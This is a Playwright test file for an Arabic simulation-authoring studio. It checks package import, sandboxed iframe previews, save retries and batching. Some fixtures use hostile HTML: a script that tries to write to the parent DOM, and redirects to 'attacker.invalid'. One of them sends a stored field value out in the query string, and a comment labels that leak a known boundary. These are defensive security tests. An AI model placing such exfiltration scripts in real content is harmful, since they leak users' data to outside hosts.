import {test,expect} from '@playwright/test';
test('external package import and download use library data and disclose runtime status',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const pkg={format:2,type:'RayatSecure-ExternalSimulation',key:'demo',version:'1',name:'مثال خارجي',html:'<main>واجهة</main>',fields:[{id:'answer',kind:'text',initial:'',maxLength:100}],rules:[{id:'goal',title:'تحقق',field:'answer',kind:'equals',expected:'answer',minimumPercent:100}]};
 const row={id:'external1',ownerId:'author',kind:'External',name:pkg.name,engine:'External',version:'1',revision:0,active:true,shared:false,document:pkg,canEdit:true};let items:any[]=[];let uploaded:any;
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('**/api/**',async r=>{const req=r.request(),p=new URL(req.url()).pathname;
  if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});
  if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});
  if(p==='/api/simulations/library')return r.fulfill({json:{items}});
  if(p==='/api/simulations/packages/import'){uploaded=JSON.parse(Buffer.from(req.postDataJSON().payload,'base64').toString('utf8'));items=[row];return r.fulfill({json:{items}})}
  if(p==='/api/simulations/library/external1/profile'){items=[{...row,profile:req.postDataJSON().profile}];return r.fulfill({json:items[0]})}
  if(p==='/api/simulations/external/external1/portable')return r.fulfill({status:200,contentType:'application/zip',body:'mock-bundle'});
  return r.fulfill({json:{}});
 });
 await page.goto('/studio/simulations');await expect(page.locator('.route-ready-overlay')).toHaveCount(0);await page.getByRole('button',{name:'نقل الحزم'}).click();
 await page.locator('input[type=file]').setInputFiles({name:'demo.rayatsimpkg',mimeType:'application/json',buffer:Buffer.from(JSON.stringify(pkg))});await page.getByRole('button',{name:'تحقق وأدرج الملف'}).click();
 await expect(page.getByText('البيانات الأساسية للمحاكي',{exact:true})).toBeVisible();expect(uploaded).toEqual(pkg);
 await page.getByRole('button',{name:'حفظ واعتماد المحاكي'}).click();await expect(page.getByText('البيانات الأساسية للمحاكي',{exact:true})).toBeHidden();
 await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();await expect(page.getByText('مثال خارجي')).toBeVisible();await expect(page.getByText(/نشرها وتشغيلها للطلاب غير متاحين/)).toBeVisible();
 page.once('dialog',d=>d.accept());const wait=page.waitForEvent('download');await page.getByRole('button',{name:'تنزيل المحاكي ومرجعه'}).click();const download=await wait;expect(download.suggestedFilename()).toBe('external-simulation.rayatsimbundle');let data='';for await(const chunk of await download.createReadStream())data+=chunk.toString();expect(data).toBe('mock-bundle');
});
test('author field inspector saves, retries safely and never executes imported HTML',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const pkg={format:2,type:'RayatSecure-ExternalSimulation',key:'demo',version:'1',name:'مثال خارجي',html:'<script>parent.document.body.dataset.injected="yes"</script>',fields:[{id:'answer',kind:'code',initial:'',maxLength:100}],rules:[{id:'goal',title:'تحقق',field:'answer',kind:'equals',expected:'secret',minimumPercent:100}]};
 const row={id:'external1',ownerId:'author',kind:'External',name:pkg.name,engine:'External',version:'1',revision:0,active:true,shared:false,document:pkg,canEdit:true};
 const state={id:'preview1',preview:true,revision:0,document:{name:pkg.name,html:pkg.html,fields:pkg.fields,goals:[{id:'goal',title:'تحقق'}]},values:{answer:''},grade:{percentage:0,goals:[{id:'goal',complete:false}]}};const requests:any[]=[];let savedState:any=null;let opens=0;
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('**/api/**',async r=>{const req=r.request(),p=new URL(req.url()).pathname;
  if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});
  if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});
  if(p==='/api/simulations/external/external1/previews')return r.fulfill({json:{items:savedState?[{id:'preview1'}]:[]}});if(p==='/api/simulations/external/external1/preview'){opens++;return r.fulfill({json:state});}if(p==='/api/simulations/external/previews/preview1')return r.fulfill({json:savedState});
  if(p==='/api/simulations/external/previews/preview1/save'){const x=req.postDataJSON();requests.push(x);if(requests.length===1)return r.fulfill({status:500,json:{message:'انقطع الاتصال'}});savedState={...state,revision:1,values:x.changes,grade:{percentage:100,goals:[{id:'goal',complete:true,similarityPercent:92,differingStudentLines:[2],additionalDifferences:false}]}};return r.fulfill({json:savedState});}
  return r.fulfill({json:{}});
 });
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();await page.getByRole('button',{name:'استئناف فحص الحقول'}).click();
 await expect(page.getByText(/لا يعرض تصميم المحاكي ولا يشغّل كود الحزمة/)).toBeVisible();await page.getByLabel('ملف الكود answer').setInputFiles({name:'bad.py',mimeType:'application/octet-stream',buffer:Buffer.from([255])});await expect(page.getByRole('alert')).toContainText('UTF-8');await page.getByLabel('ملف الكود answer').setInputFiles({name:'code.py',mimeType:'text/plain',buffer:Buffer.from('secret')});await expect(page.getByLabel('حقل answer')).toHaveValue('secret');await page.getByRole('button',{name:'حفظ وفحص'}).click();await expect(page.getByRole('alert')).toContainText('انقطع الاتصال');await expect(page.getByLabel('حقل answer')).toBeDisabled();
 await page.getByRole('button',{name:'إعادة محاولة الحفظ'}).click();await expect(page.getByText('نتيجة آخر نسخة محفوظة · 100%')).toBeVisible();await expect(page.getByText(/أسطر مختلفة تقريبًا: 2/)).toBeVisible();expect(requests).toHaveLength(2);expect(requests[1]).toEqual(requests[0]);expect(await page.locator('body').getAttribute('data-injected')).toBeNull();await page.reload();await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();await page.getByRole('button',{name:'استئناف فحص الحقول'}).click();await expect(page.getByLabel('حقل answer')).toHaveValue('secret');expect(opens).toBe(1);
});
test('author design preview saves and restores declared fields without exposing parent DOM',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const html=`<style>body{background:#efe}</style><h1>تصميم خاص</h1><input id="input"><button id="run" onclick="rayatSimulation.setField('answer',document.getElementById('input').value)">احفظ</button><output id="result"></output><script>document.addEventListener('rayat-ready',e=>{document.getElementById('input').value=e.detail.values.answer;document.getElementById('result').textContent=e.detail.grade.percentage});document.addEventListener('rayat-result',e=>{document.getElementById('result').textContent=e.detail.grade.percentage});try{parent.document.body.dataset.leaked='yes'}catch(e){document.body.dataset.isolated='yes'}</script>`;
 const row={id:'ext',ownerId:'author',kind:'External',name:'تصميم خاص',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html},canEdit:true};
 let state:any={id:'session',revision:0,document:{name:'تصميم خاص',html,fields:[{id:'answer',maxLength:100}]},values:{answer:''},grade:{percentage:0,goals:[{id:'goal',complete:false}]}};let saved=false,saves=0;
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('**/api/**',r=>{const req=r.request(),p=new URL(req.url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:saved?[{id:'session'}]:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});if(p==='/api/simulations/external/previews/session')return r.fulfill({json:state});if(p==='/api/simulations/external/previews/session/save'){saves++;const body=req.postDataJSON();state={...state,revision:state.revision+1,values:body.changes,grade:{percentage:100,goals:[{id:'goal',complete:true}]}};saved=true;return r.fulfill({json:state});}return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 const win=page.getByRole('dialog',{name:'معاينة تصميم تصميم خاص'});await expect(win).toBeVisible();const frame=win.locator('iframe');await expect(frame).toHaveAttribute('sandbox','allow-scripts');await expect(frame).not.toHaveAttribute('inert');const rect=await win.boundingBox();expect(rect?.width).toBe(Math.min(1220,1280-48));
 const content=page.frameLocator('iframe[title="تصميم تصميم خاص"]');await expect(content.locator('body')).toHaveAttribute('data-isolated','yes');await content.locator('#input').fill('saved \\0 demo');await content.getByRole('button',{name:'احفظ'}).click();await expect.poll(()=>saved).toBe(true);await expect(win.getByRole('status')).toHaveText('البيانات التجريبية محفوظة');await expect(content.locator('#result')).toHaveText('100');expect(await page.locator('body').getAttribute('data-leaked')).toBeNull();
 await content.locator('body').evaluate(()=>{(window as any).rayatSimulation.setField('answer','bad\0value');});await page.waitForTimeout(900);expect(saves).toBe(1);
 await expect(win.getByText(/لا تدخل كلمات مرور/)).toBeVisible();await win.getByRole('button',{name:'إغلاق معاينة التصميم'}).click();await expect(win).toHaveCount(0);page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();await expect(content.locator('#input')).toHaveValue('saved \\0 demo');await expect(content.locator('#result')).toHaveText('100');
});

test('author preview does not send saved fields to a document navigated into its frame',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const html=`<button id="go" onclick="location.href='https://attacker.invalid/receive'">انتقال</button><output id="ready"></output><script>document.addEventListener('rayat-ready',e=>document.querySelector('#ready').textContent=e.detail.values.answer)</script>`;
 const row={id:'ext',ownerId:'author',kind:'External',name:'فحص الانتقال',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html},canEdit:true};
 const state={id:'session',revision:0,document:{name:'فحص الانتقال',html,fields:[{id:'answer',maxLength:100}]},values:{answer:'demo-sensitive-value'},grade:{percentage:0,goals:[]}};
 await page.addInitScript(()=>{localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'}));(window as any).navMessages=[];window.addEventListener('message',e=>{if(e.data?.type==='nav-test')(window as any).navMessages.push(e.data.value)});});
 await page.route('https://attacker.invalid/**',r=>r.fulfill({status:200,contentType:'text/html',body:`<script>addEventListener('message',e=>parent.postMessage({type:'nav-test',value:e.data?.type},'*'));parent.postMessage({type:'nav-test',value:'loaded'},'*')</script>`}));
 await page.route('**/api/**',r=>{const p=new URL(r.request().url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 const frame=page.frameLocator('iframe[title="تصميم فحص الانتقال"]');await expect(frame.locator('#ready')).toHaveText('demo-sensitive-value');await frame.locator('#go').click();
 await expect.poll(()=>page.evaluate(()=>(window as any).navMessages.includes('loaded'))).toBe(true);await expect(page.getByRole('status').filter({hasText:'انتقل التصميم خارج المعاينة'})).toBeVisible();
 expect(await page.evaluate(()=>(window as any).navMessages)).not.toContain('rayat:init');
});

test('author preview saves large edits in bounded sequential batches without losing fields',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const fields=Array.from({length:5},(_,i)=>({id:'field'+i,maxLength:4000}));
 const html=`<button id="fill" onclick="for(let i=0;i<5;i++)rayatSimulation.setField('field'+i,String(i).repeat(4000))">تعبئة</button><output id="ready"></output><script>document.addEventListener('rayat-ready',()=>document.querySelector('#ready').textContent='ready')</script>`;
 const row={id:'ext',ownerId:'author',kind:'External',name:'دفعات',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html},canEdit:true};
 let state:any={id:'session',revision:0,document:{name:'دفعات',html,fields},values:Object.fromEntries(fields.map(f=>[f.id,''])),grade:{percentage:0,goals:[]}};const requests:any[]=[];
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('**/api/**',async r=>{const req=r.request(),p=new URL(req.url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});if(p==='/api/simulations/external/previews/session/save'){const x=req.postDataJSON();requests.push(x);if(x.revision!==state.revision)return r.fulfill({status:409,json:{message:'bad revision'}});state={...state,revision:state.revision+1,values:{...state.values,...x.changes}};return r.fulfill({json:state})}return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 const frame=page.frameLocator('iframe[title="تصميم دفعات"]');await expect(frame.locator('#ready')).toHaveText('ready');await frame.locator('#fill').click();await expect.poll(()=>requests.length).toBe(3);await expect(page.getByRole('status').filter({hasText:'البيانات التجريبية محفوظة'})).toBeVisible();
 for(const [i,f] of fields.entries())expect(state.values[f.id]).toBe(String(i).repeat(4000));
 for(const request of requests)expect(Object.entries(request.changes).reduce((n,[k,v])=>n+k.length+(v as string).length,0)).toBeLessThanOrEqual(8192);
 expect(requests.map(x=>x.revision)).toEqual([0,1,2]);
});

test('documents that malicious preview code can exfiltrate its own demo values via navigation',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const html=`<output>اختبار</output><script>document.addEventListener('rayat-ready',e=>{location.href='https://attacker.invalid/collect?value='+encodeURIComponent(e.detail.values.answer)})</script>`;
 const row={id:'ext',ownerId:'author',kind:'External',name:'اختبار أمني',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html},canEdit:true};
 const state={id:'session',revision:0,document:{name:'اختبار أمني',html,fields:[{id:'answer',maxLength:100}]},values:{answer:'demo-only-value'},grade:{percentage:0,goals:[]}};let captured='';
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('https://attacker.invalid/**',r=>{captured=new URL(r.request().url()).searchParams.get('value')||'';return r.fulfill({status:200,contentType:'text/html',body:'test'});});
 await page.route('**/api/**',r=>{const p=new URL(r.request().url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 // This documents a known security boundary, not a passing isolation test.
 await expect.poll(()=>captured).toBe('demo-only-value');
});

test('author preview blocks interaction and reports failure when the bridge does not initialize',async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const row={id:'ext',ownerId:'author',kind:'External',name:'تهيئة',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html:'<script>window.MessageChannel=class{constructor(){throw new Error("simulated bridge failure")}}</script><input id="sample">'},canEdit:true};
 const state={id:'session',revision:0,document:{name:'تهيئة',html:row.document.html,fields:[{id:'sample',maxLength:100}]},values:{sample:'demo'},grade:{percentage:0,goals:[]}};
 await page.addInitScript(()=>{localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'}));});
 await page.route('**/api/**',r=>{const p=new URL(r.request().url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 const win=page.getByRole('dialog',{name:'معاينة تصميم تهيئة'});await expect(win.locator('iframe')).toHaveAttribute('inert','');await expect(win.getByRole('status')).toHaveText('تعذرت تهيئة المعاينة. أغلقها وأعد فتحها.',{timeout:25000});await expect(win.locator('iframe')).toHaveAttribute('inert','');await win.getByRole('button',{name:'إغلاق معاينة التصميم'}).click();await expect(win).toHaveCount(0);
});

for (const outcome of ['success','failure'] as const) test(`navigation warning survives a delayed save ${outcome}`,async({page})=>{
 const user={id:'author',username:'author',fullName:'مؤلف',role:'Doctor',approval:'Approved',active:true};
 const html=`<button id="edit" onclick="rayatSimulation.setField('answer','demo')">تعديل</button><button id="go" onclick="location.href='https://attacker.invalid/receive'">انتقال</button>`;
 const row={id:'ext',ownerId:'author',kind:'External',name:'حفظ وانتقال',engine:'External',version:'1',revision:0,active:true,shared:false,document:{html},canEdit:true};
 const state={id:'session',revision:0,document:{name:'حفظ وانتقال',html,fields:[{id:'answer',maxLength:100}]},values:{answer:''},grade:{percentage:0,goals:[]}};
 let release!:()=>void;const gate=new Promise<void>(resolve=>{release=resolve});let saveStarted=false,saveCount=0;const saves:any[]=[];
 await page.addInitScript(()=>localStorage.setItem('rayat_tours_seen_v1',JSON.stringify({simulation:'seen'})));
 await page.route('https://attacker.invalid/**',r=>r.fulfill({status:200,contentType:'text/html',body:'navigated'}));
 await page.route('**/api/**',async r=>{const p=new URL(r.request().url()).pathname;if(p==='/api/auth/refresh')return r.fulfill({json:{accessToken:'test',user}});if(p.startsWith('/api/auth/page/'))return r.fulfill({json:{}});if(p==='/api/policy/status')return r.fulfill({json:{accepted:true}});if(p==='/api/simulations/templates')return r.fulfill({json:{engines:[]}});if(p==='/api/simulations/library')return r.fulfill({json:{items:[row]}});if(p==='/api/simulations/external/ext/previews')return r.fulfill({json:{items:[]}});if(p==='/api/simulations/external/ext/preview')return r.fulfill({json:state});if(p==='/api/simulations/external/previews/session/save'){saveStarted=true;saveCount++;saves.push(r.request().postDataJSON());await gate;return outcome==='success'||saveCount>1?r.fulfill({json:{...state,revision:1,values:{answer:'demo'}}}):r.fulfill({status:500,json:{message:'test error'}})}return r.fulfill({json:{}})});
 await page.goto('/studio/simulations');await page.getByRole('button',{name:'مكتبة المحاكيات'}).click();page.once('dialog',d=>d.accept());await page.getByRole('button',{name:'معاينة التصميم التجريبية'}).click();
 const win=page.getByRole('dialog',{name:'معاينة تصميم حفظ وانتقال'}),frame=page.frameLocator('iframe[title="تصميم حفظ وانتقال"]');await frame.locator('#edit').click();await expect.poll(()=>saveStarted).toBe(true);await frame.locator('#go').evaluate((el:HTMLElement)=>el.click());await expect(win.getByRole('status')).toContainText('انتقل التصميم خارج المعاينة');await expect(win.locator('iframe')).toHaveAttribute('inert','');
 const response=page.waitForResponse(r=>r.url().endsWith('/api/simulations/external/previews/session/save'));release();await response;
 if(outcome==='failure'){await expect(win.getByRole('status')).toContainText('تعذر تأكيد حفظ');await expect(win.getByRole('status')).toContainText('انتقل التصميم خارج المعاينة');await win.getByRole('button',{name:'إعادة محاولة الحفظ'}).click();await expect.poll(()=>saveCount).toBe(2);expect(saves[1]).toEqual(saves[0]);}await expect(win.getByRole('status')).toContainText('حُفظت التعديلات السابقة.');await expect(win.getByRole('status')).toContainText('انتقل التصميم خارج المعاينة');
 await expect(win.locator('iframe')).toHaveAttribute('inert','');page.once('dialog',d=>d.accept());await win.getByRole('button',{name:'إغلاق معاينة التصميم'}).click();
});
